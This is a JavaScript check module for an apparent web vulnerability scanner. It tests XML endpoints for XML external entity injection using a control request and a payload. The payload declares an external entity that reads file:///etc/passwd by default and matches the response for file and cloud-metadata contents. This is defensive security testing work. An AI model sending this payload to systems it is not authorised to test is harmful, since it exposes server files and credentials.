'use strict';

module.exports = {
  id: 'xxe',
  name: 'XML external entity (XXE)',
  category: 'Injection',
  severity: 'High',
  proofVersion: 2,
  description: 'Posts an XML document with an external entity pointing at a local file. A response containing the file marker proves the parser resolved the entity; the same primitive can reach internal HTTP services and cloud metadata.',
  tags: ['xxe', 'xml', 'file-read'],
  params: [
    { name: 'path', label: 'XML endpoint', default: '/xxe', placeholder: '/api/import' },
    { name: 'file', label: 'Entity target', default: 'file:///etc/passwd' },
  ],
  async run(ctx) {
      const path = String(ctx.params.path || '/xxe');
      const file = String(ctx.params.file || 'file:///etc/passwd');
      const markers = [
        { re: /root:x:0:0:/, label: 'file read' },
        { re: /\[extensions\]/i, label: 'Windows file read' },
        { re: /ami-id|instance-id/i, label: 'metadata read' },
      ];
      const post = (body) => ctx.http(path, {
        method: 'POST',
        headers: { 'Content-Type': 'application/xml' },
        body,
      });

      /* Negative control: the SAME document with no entity declaration and a
         literal placeholder instead of the reference. If the marker still comes
         back, the endpoint is not expanding an external entity - it is returning
         that content for some other reason (a canned response, an error quoting
         the file, a fixture). This is the control that separates XXE from "the
         response happens to contain /etc/passwd". */
      const controlXml = '<?xml version="1.0" encoding="UTF-8"?>\n<root><name>nexus-no-entity</name></root>';
      const control = await post(controlXml);
      if (!control.ok) { ctx.log(`control request failed: ${control.error}`); return; }
      if (typeof ctx.control === 'function') ctx.control('control:no-entity-declaration');
      const controlHit = markers.find((marker) => marker.re.test(String(control.body || '')));
      if (controlHit) {
        ctx.log(`the document without any entity also returns ${controlHit.label}; the content is not entity expansion`);
        return;
      }
      ctx.log(`control (no entity) -> ${control.status}, no file content`);

      const xml = `<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE root [ <!ENTITY xxe SYSTEM "${file}"> ]>\n<root><name>&xxe;</name></root>`;
      const res = await post(xml);
      if (!res.ok) { ctx.log(`request failed: ${res.error}`); return; }
      const body = String(res.body || '');
      const hit = markers.find((marker) => marker.re.test(body));
      ctx.log(`status ${res.status}, entity resolved=${Boolean(hit)}`);
      if (!hit) return;
      ctx.finding({
        severity: 'High',
        title: `XXE: ${hit.label} via external entity`,
        endpoint: res.url,
        payload: file,
        confidence: 'confirmed',
        evidence: {
          status: res.status,
          entity: file,
          marker: hit.label,
          control: { entityDeclared: false, status: control.status, markerPresent: false, meaning: 'the file content appears only when the external entity is declared' },
          sample: body.slice(0, 500),
        },
      });
    },
};
